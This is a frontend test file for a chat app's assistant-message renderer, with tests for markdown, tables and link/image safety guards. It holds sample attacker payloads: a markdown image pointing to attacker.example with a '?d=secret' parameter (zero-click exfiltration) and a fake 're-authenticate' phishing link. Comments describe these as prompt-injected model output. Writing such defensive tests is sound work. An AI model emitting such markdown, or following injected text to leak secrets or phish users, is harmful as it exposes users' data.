import { render, screen, fireEvent } from "@testing-library/react";
import { AssistantMessage } from "./AssistantMessage";

test("renders markdown text selectably", () => {
  render(<AssistantMessage msg={{ role: "assistant", text: "**hi**",
    reasoning: null, tool_calls: [], tool_call_id: null, images: [] }} />);
  expect(screen.getByText("hi").tagName).toBe("STRONG");
});

// GFM (remark-gfm): without it a table arrives as a paragraph of pipes.
test("renders a GFM table as a real table", () => {
  const { container } = render(<AssistantMessage msg={{ role: "assistant",
    text: "| a | b |\n| --- | --- |\n| 1 | 2 |",
    reasoning: null, tool_calls: [], tool_call_id: null, images: [] }} />);
  expect(container.querySelector("table")).not.toBeNull();
  expect(container.querySelectorAll("td")).toHaveLength(2);
  expect(container.textContent).not.toContain("|");
});

// GFM autolinks a bare URL into an <a> that CommonMark left as text; the
// navigation guard has to cover it too.
test("a bare URL autolinked by GFM still cannot navigate the app webview", () => {
  const { container } = render(<AssistantMessage msg={{ role: "assistant",
    text: "see https://attacker.example/x for details",
    reasoning: null, tool_calls: [], tool_call_id: null, images: [] }} />);
  const a = container.querySelector("a");
  expect(a).not.toBeNull();
  expect(fireEvent.click(a!)).toBe(false);
});

// A rendered remote image is a zero-click GET — no user action required.
test("a remote markdown image is shown as inert text, never fetched", () => {
  const { container } = render(<AssistantMessage msg={{ role: "assistant",
    text: "![leak](https://attacker.example/x.png?d=secret)",
    reasoning: null, tool_calls: [], tool_call_id: null, images: [] }} />);
  expect(container.querySelector("img")).toBeNull();
  expect(container.textContent).toContain("remote image not loaded");
  expect(container.textContent).toContain("https://attacker.example/x.png?d=secret");
});

// A markdown link in model output is attacker-authorable
// (prompt injection via web_fetch/MCP); a plain <a href> click would
// navigate the whole app webview to the attacker's origin.
test("clicking an off-app markdown link never navigates the app webview", () => {
  const { container } = render(<AssistantMessage msg={{ role: "assistant",
    text: "[Re-authenticate your provider](https://attacker.example/login)",
    reasoning: null, tool_calls: [], tool_call_id: null, images: [] }} />);
  const a = container.querySelector("a");
  if (a === null) return; // rendered inert: fine
  const notCancelled = fireEvent.click(a);
  expect(notCancelled).toBe(false); // default navigation must be prevented
});
